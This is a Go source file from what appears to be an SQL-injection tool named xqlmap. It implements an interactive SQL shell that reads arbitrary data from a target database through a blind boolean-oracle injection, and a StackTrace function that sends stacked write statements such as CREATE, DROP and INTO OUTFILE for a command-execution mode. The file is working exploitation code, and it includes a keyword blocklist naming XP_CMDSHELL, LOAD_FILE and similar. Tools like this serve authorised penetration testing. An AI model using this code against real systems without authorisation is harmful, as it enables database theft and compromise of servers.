// Package shell is an interactive SQL console over a confirmed injection.
//
// Design notes:
//   - The transport is a *boolean oracle*: every query becomes
//     `<param>' AND (<query>) ...` and the answer is read from the response
//     differential. That works on any confirmed blind injection, which is the
//     common case, and it never assumes stacked queries are available.
//   - Multi-row results are joined with newline inside the DBMS
//     (GROUP_CONCAT ... SEPARATOR 0x0a), so no in-band delimiter can collide
//     with the data.
//   - Extraction itself (bisection) lives in the Rust kernel; this package only
//     supplies the oracle and the rendering.
package shell

import (
	"bufio"
	"context"
	"errors"
	"fmt"
	"io"
	"strconv"
	"strings"
	"time"

	"github.com/xqlmap/xqlmap/internal/cli"
	"github.com/xqlmap/xqlmap/internal/detect"
	"github.com/xqlmap/xqlmap/internal/enum"
	"github.com/xqlmap/xqlmap/internal/httpx"
	"github.com/xqlmap/xqlmap/internal/kernel"
	"github.com/xqlmap/xqlmap/internal/logx"
	"github.com/xqlmap/xqlmap/internal/payload"
	"github.com/xqlmap/xqlmap/internal/target"
)

// Shell executes queries against one finding.
type Shell struct {
	Log    *logx.Logger
	HTTP   *httpx.Client
	Opts   *cli.Options
	Target *target.Target
	Point  target.Point
	DBMS   string
	// Boundary is the injection context detection proved (numeric, quoted,
	// parenthesised...). Hardcoding a quote here broke every numeric point.
	Boundary payload.Boundary

	// WriteMode is set by the command-execution engine only: it allows the
	// statements an execution plan needs (CREATE FUNCTION, DROP, config
	// changes) while the default console stays strictly read-only.
	WriteMode bool

	// Reference responses for the boolean oracle.
	//
	// Length alone is not enough: a target that always renders the same template
	// gives byte-identical lengths for a true and a false answer, so the body is
	// the signal. And the references must come from the *same* query shape, so
	// they are re-derived per query from two sentinels (always-true and
	// always-false comparisons) instead of from a generic 1=1 / 1=2 pair.
	refTrue  *httpx.Response
	refFalse *httpx.Response
	Out      io.Writer
}

// New builds a shell bound to a confirmed boolean injection.
func New(l *logx.Logger, h *httpx.Client, o *cli.Options, t *target.Target, f detect.Finding, out io.Writer) (*Shell, error) {
	var pt *target.Point
	for i := range t.Points {
		if t.Points[i].Name == f.Param && t.Points[i].Location == f.Location {
			pt = &t.Points[i]
		}
	}
	if pt == nil {
		return nil, fmt.Errorf("injection point %q is not in the target's parameter list", f.Param)
	}
	dbms := f.DBMS
	if o.DBMS != "" {
		dbms = o.DBMS
	}
	if dbms == "" {
		return nil, fmt.Errorf("shell needs a DBMS: fingerprinting did not identify one (use --dbms)")
	}
	if d, _, _, err := kernel.NormalizeDialect(dbms); err == nil && d != "" {
		dbms = d
	}
	return &Shell{Log: l, HTTP: h, Opts: o, Target: t, Point: *pt, DBMS: dbms, Boundary: payload.TagFor(f.Boundary), Out: out}, nil
}

// fire sends one payload for the bound parameter.
func (s *Shell) fire(ctx context.Context, value string) *httpx.Response {
	u, body, ck := s.Target.Request(s.Point, value, s.Opts.Cookie)
	extra := map[string]string{}
	if s.Point.Location == "COOKIE" && ck != "" {
		extra["Cookie"] = ck
	}
	s.Log.Payload(value)
	if s.Log.Verbose > 0 {
		fmt.Fprintf(s.Log.Err, "[shell] %s %s\n", s.Target.Method, u)
	}
	return s.HTTP.Do(ctx, s.Target.Method, u, body, extra)
}

// prepare derives the true/false reference shapes from predicates that do
// not depend on the query result. The old sentinels (first char <=255 /
// <=0) collapsed for empty, NULL, or non-Latin-1 results, so a perfectly
// good oracle was reported missing.
func (s *Shell) prepare(ctx context.Context) error {
	rt := s.fire(ctx, s.Boundary.Inject(s.Point.Value, "1=1"))
	rf := s.fire(ctx, s.Boundary.Inject(s.Point.Value, "1=2"))
	if rt.Err != nil || rf.Err != nil {
		return fmt.Errorf("sentinel probes failed: %v / %v", rt.Err, rf.Err)
	}
	if rt.Hash == rf.Hash {
		return errors.New("the always-true and always-false probes came back identical: " +
			"either this parameter has no boolean oracle or the target cannot evaluate this query")
	}
	s.refTrue, s.refFalse = rt, rf
	return nil
}

// oracle answers "is the predicate true" for the current payload.
func (s *Shell) oracle(ctx context.Context, payload string) (bool, error) {
	r := s.fire(ctx, payload)
	if r.Err != nil {
		return false, r.Err
	}
	// Exact match wins; otherwise fall back to a content similarity score.
	answer, how := true, "hash"
	switch {
	case r.Hash == s.refTrue.Hash:
	case r.Hash == s.refFalse.Hash:
		answer, how = false, "hash"
	default:
		st, sf := similarity(r, s.refTrue), similarity(r, s.refFalse)
		answer, how = st >= sf, "similarity"
		if st == sf {
			return false, fmt.Errorf("ambiguous answer (both references score %.1f) for payload %q", st, payload)
		}
	}
	if s.Log.Verbose >= 5 {
		fmt.Fprintf(s.Log.Err, "[oracle] %v via %s · len=%d body=%q\n", answer, how, r.Len, clip(string(r.Body), 90))
	}
	return answer, nil
}

// templateFor wraps a SELECT so that position {i} can be bisected, using
// the dialect's substring primitive and the proven boundary. The old form
// hardcoded MySQL ASCII(SUBSTRING(...)) behind a single quote, which is a
// syntax error on SQLite/Oracle and on numeric injection points.
func (s *Shell) templateFor(query string) (string, error) {
	expr := strings.TrimSpace(query)
	if e, err := kernel.ShellExpr(expr, s.DBMS); err == nil && e != "" {
		expr = e
	}
	bin := enum.SubstringByteTemplate(s.DBMS, expr)
	return s.Boundary.Inject(s.Point.Value, bin), nil
}

// Query runs any SELECT and returns the newline-joined cells.
func (s *Shell) Query(ctx context.Context, query string) (string, error) {
	query = strings.TrimSpace(query)
	if query == "" {
		return "", errors.New("empty query")
	}
	if !s.WriteMode {
		if err := checkReadOnly(query); err != nil {
			return "", err
		}
	}
	tpl, err := s.templateFor(query)
	if err != nil {
		return "", err
	}
	if err := s.prepare(ctx); err != nil {
		return "", err
	}
	maxLen := 4096
	if v := strings.TrimSpace(s.Opts.Raw["max-len"]); v != "" {
		if n, err := strconv.Atoi(v); err == nil && n > 0 {
			maxLen = n
		}
	}
	res, err := kernel.BlindCells(tpl, maxLen, "", func(ev kernel.Event) error {
		if ev.Type != "oracle" {
			return nil
		}
		ok, err := s.oracle(ctx, ev.Payload)
		if err != nil {
			return err
		}
		if ok {
			return kernel.ErrTrue
		}
		return nil
	})
	if err != nil {
		return "", err
	}
	raw, _ := res["raw"].(string)
	raw = strings.TrimRight(raw, "\x00")
	if t, _ := res["truncated"].(bool); t {
		s.Log.Warnf("shell: result truncated at %d chars (--max-len)", maxLen)
	}
	if a, _ := res["aborted"].(bool); a {
		s.Log.Warnf("shell: extraction aborted early; result is partial")
	}
	if o, _ := res["outside_alphabet"].(bool); o {
		s.Log.Warnf("shell: result contains characters outside the extraction alphabet")
	}
	// --no-cast is honoured here: the cell is whatever the oracle produced.
	strategy := "decimal"
	if s.Opts.HexConvert {
		strategy = "hex"
	}
	{
		cells := strings.Split(raw, "\n")
		for i, c := range cells {
			cells[i] = castCell(c, s.Opts.NoCast, strategy)
		}
		raw = strings.Join(cells, "\n")
	}
	if q, ok := res["queries"].(float64); ok {
		s.Log.Debugf("shell: %d oracle questions", int(q))
	}
	return raw, nil
}

// checkReadOnly is the gate for the default console: only reads.
func checkReadOnly(q string) error {
	if !looksLikeSelect(q) {
		return errors.New("only read-only SELECT statements are allowed in the shell " +
			"(command execution is a separate, acknowledged mode: --os-cmd/--os-shell)")
	}
	return nil
}

// StackTrace sends `stmt` as a stitched second statement.
//
// Two shapes, because SQL has two:
//
//   - an expression (SELECT …) is wrapped between the plan's markers so its
//     result can be read back out of the page;
//   - a statement (DDL/DML: CREATE/DROP/ALTER…) is sent as-is. Wrapping DDL in
//     COALESCE((…)) — as an earlier version did — is not valid SQL anywhere
//     except on a test double, and would fail on a real server.
//
// Unlike Query this is not limited to reads: the command-execution engine is the
// only caller, and only after the acknowledgement gate.
func (s *Shell) StackTrace(ctx context.Context, stmt string, plan *kernel.OsPlan) (string, error) {
	cm := commentFor(s.DBMS)
	inner := strings.TrimSpace(strings.TrimSuffix(strings.TrimSpace(stmt), ";"))
	pre, suf := "xq<", ">xq"
	if plan != nil && plan.Readback != nil {
		pre, suf = plan.Readback.Prefix, plan.Readback.Suffix
	}

	var payload string
	if isExpression(inner) {
		cell := enum.ConcatExpr(s.DBMS, "'"+pre+"'", "("+inner+")", "'"+suf+"'")
		payload = fmt.Sprintf("%s%s; SELECT %s%s", s.Point.Value, s.Boundary.Prefix, cell, cm)
	} else {
		payload = fmt.Sprintf("%s%s; %s%s", s.Point.Value, s.Boundary.Prefix, inner, cm)
	}
	r := s.fire(ctx, payload)
	if r.Err != nil {
		return "", r.Err
	}
	if r.Status >= 500 {
		return "", fmt.Errorf("target rejected the statement (HTTP %d): %s", r.Status, clip(bodyText(r), 160))
	}
	out := between(string(r.Body), pre, suf)
	if out == "" && isExpression(inner) {
		return "", fmt.Errorf("no result marker in the response (statement may not have executed): %s",
			clip(bodyText(r), 160))
	}
	return out, nil
}

// isExpression reports whether a statement yields a value that can be wrapped in
// a COALESCE() and read back.
func isExpression(stmt string) bool {
	up := strings.ToUpper(strings.TrimSpace(stmt))
	if strings.Contains(up, "INTO DUMPFILE") || strings.Contains(up, "INTO OUTFILE") {
		return false // cannot be wrapped in a scalar subquery
	}
	if strings.HasPrefix(up, "SELECT ") || strings.HasPrefix(up, "(") {
		return true
	}
	for _, ddl := range []string{"CREATE ", "DROP ", "ALTER ", "INSERT ", "UPDATE ", "DELETE ", "TRUNCATE ", "EXEC ", "CALL ", "BEGIN ", "DECLARE ", "SET "} {
		if strings.HasPrefix(up, ddl) {
			return false
		}
	}
	return true
}

func bodyText(r *httpx.Response) string {
	b := string(r.Body)
	return strings.ReplaceAll(b, "\n", " ")
}

// between returns the text between two markers, or "" when they are absent.
func between(s, pre, suf string) string {
	i := strings.Index(s, pre)
	if i < 0 {
		return ""
	}
	i += len(pre)
	j := strings.Index(s[i:], suf)
	if j < 0 {
		return ""
	}
	return s[i : i+j]
}

// looksLikeSelect is a deliberately strict allow-list: the shell cannot be used
// to modify a target database.
func looksLikeSelect(q string) bool {
	// Normalise first: "INTO/**/OUTFILE" and "INTO\nOUTFILE" must not slip
	// past a substring blacklist written with single spaces.
	upper := strings.ToUpper(q)
	var b strings.Builder
	lastSpace := true
	for _, r := range upper {
		if (r >= 'A' && r <= 'Z') || (r >= '0' && r <= '9') || r == '_' {
			b.WriteRune(r)
			lastSpace = false
		} else if !lastSpace {
			b.WriteByte(' ')
			lastSpace = true
		}
	}
	norm := " " + strings.TrimSpace(b.String()) + " "
	head := strings.TrimSpace(norm)
	if !strings.HasPrefix(head, "SELECT ") && head != "SELECT" &&
		!strings.HasPrefix(head, "WITH ") && !strings.HasPrefix(head, "SHOW ") {
		return false
	}
	for _, bad := range []string{
		" INTO OUTFILE ", " INTO DUMPFILE ", " DROP ", " DELETE ", " UPDATE ",
		" INSERT ", " TRUNCATE ", " ALTER ", " CREATE ", " GRANT ", " REVOKE ",
		" XP_CMDSHELL ", " LOAD_FILE ", " PG_READ_FILE ", " OPENROWSET ",
		" SHUTDOWN ", " COPY ",
	} {
		if strings.Contains(norm, bad) {
			return false
		}
	}
	return true
}

// Run is the REPL. It returns when the user types `exit`, `quit`, or stdin ends.
func (s *Shell) Run(ctx context.Context, in io.Reader) error {
	rd := bufio.NewReader(in)
	fmt.Fprintf(s.Out, "xqlmap SQL shell — %s · %s · param=%s\n", s.DBMS, s.Target.URL(), s.Point.Name)
	fmt.Fprintf(s.Out, "read-only SELECT queries. type \\help for commands, \\q to quit.\n\n")

	for {
		fmt.Fprint(s.Out, "sql> ")
		line, err := rd.ReadString('\n')
		if err != nil && line == "" {
			fmt.Fprintln(s.Out)
			return nil
		}
		line = strings.TrimSpace(line)
		switch strings.ToLower(line) {
		case "", ";":
			continue
		case "exit", "quit", "\\q":
			return nil
		case "\\help", "help", "?":
			s.printHelp()
			continue
		case "\\dbs", "\\databases":
			s.runPreset(ctx, "databases")
			continue
		case "\\tables":
			s.runPreset(ctx, "tables")
			continue
		case "\\whoami", "\\user":
			s.runPreset(ctx, "user")
			continue
		case "\\version":
			s.runPreset(ctx, "version")
			continue
		case "\\db":
			s.runPreset(ctx, "current_db")
			continue
		}
		start := time.Now()
		out, err := s.Query(ctx, strings.TrimSuffix(line, ";"))
		if err != nil {
			fmt.Fprintf(s.Out, "error: %v\n", err)
			continue
		}
		if strings.TrimSpace(out) == "" {
			fmt.Fprintf(s.Out, "(no rows) [%s]\n", took(start))
			continue
		}
		for _, row := range strings.Split(out, "\n") {
			if row = strings.TrimSpace(row); row != "" {
				fmt.Fprintln(s.Out, row)
			}
		}
		fmt.Fprintf(s.Out, "[%s]\n", took(start))
	}
}

func (s *Shell) runPreset(ctx context.Context, kind string) {
	scope := s.Opts.DB
	if scope == "" {
		switch s.DBMS {
		case "postgresql":
			scope = "public"
		case "mssql":
			scope = "dbo"
		case "sqlite":
			scope = "main"
		}
	}
	q, err := kernel.MetadataQuery(kind, s.DBMS, scope, s.Opts.Table)
	if err != nil || q == "" {
		fmt.Fprintf(s.Out, "error: no %s query for dialect %s\n", kind, s.DBMS)
		return
	}
	out, err := s.Query(ctx, q)
	if err != nil {
		fmt.Fprintf(s.Out, "error: %v\n", err)
		return
	}
	for _, row := range strings.Split(out, "\n") {
		if row = strings.TrimSpace(row); row != "" {
			fmt.Fprintln(s.Out, row)
		}
	}
}

func (s *Shell) printHelp() {
	fmt.Fprint(s.Out, `commands
  \dbs, \tables, \db, \user, \version   dialect-aware shortcuts
  \q | exit | quit                      leave the shell
  <SELECT ...>                          run any read-only query

notes
  * the shell answers through a boolean oracle, so it also works on
    blind injections where stacked queries are unavailable
  * only SELECT / WITH / SHOW are accepted: the shell never writes
  * results are newline-joined by the DBMS, so no delimiter can collide
`)
}

func commentFor(dbms string) string {
	switch strings.ToLower(dbms) {
	case "mssql", "sybase":
		return "-- "
	case "access":
		return "--"
	}
	return "-- -"
}

// clip shortens a body for debug lines, marking the elision.
func clip(s string, n int) string {
	if len(s) <= n {
		return s
	}
	return s[:n] + "…"
}

func took(t time.Time) string { return time.Since(t).Round(10 * time.Millisecond).String() }

// similarity scores how much a response looks like a reference. Three cheap
// signals, most specific first: shared prefix, shared suffix, and the fraction
// of byte positions that agree. A page whose only difference is one word scores
// far higher against the right reference than against the other.
func similarity(a, b *httpx.Response) float64 {
	if a == nil || b == nil {
		return -1
	}
	x, y := a.Body, b.Body
	n := len(x)
	if len(y) < n {
		n = len(y)
	}
	if n == 0 {
		// empty bodies: the only thing left is the length
		return -float64(abs(a.Len - b.Len))
	}
	prefix := 0
	for prefix < n && x[prefix] == y[prefix] {
		prefix++
	}
	suffix := 0
	for suffix < n-prefix && x[len(x)-1-suffix] == y[len(y)-1-suffix] {
		suffix++
	}
	same := 0
	for i := 0; i < n; i++ {
		if x[i] == y[i] {
			same++
		}
	}
	// shared prefix/suffix dominate; the agreement ratio breaks ties; a length
	// difference is a mild penalty so a truncated page is never the best match
	return float64(prefix+suffix)*2 +
		float64(same)/float64(n)*100 +
		-float64(abs(len(x)-len(y)))*0.25
}

func abs(n int) int {
	if n < 0 {
		return -n
	}
	return n
}

// RunLines is a minimal line REPL shared by the console-style front ends: it
// prints `prompt`, reads until EOF, and stops on exit/quit/\q.
func RunLines(in io.Reader, out io.Writer, prompt, hint string, handle func(line string) bool) error {
	rd := bufio.NewReader(in)
	if hint != "" {
		fmt.Fprintln(out, hint)
	}
	for {
		fmt.Fprint(out, prompt)
		line, err := rd.ReadString('\n')
		if err != nil && line == "" {
			fmt.Fprintln(out)
			return nil
		}
		line = strings.TrimSpace(line)
		switch strings.ToLower(line) {
		case "":
			continue
		case "exit", "quit", "\\q":
			return nil
		}
		if !handle(line) {
			return nil
		}
	}
}
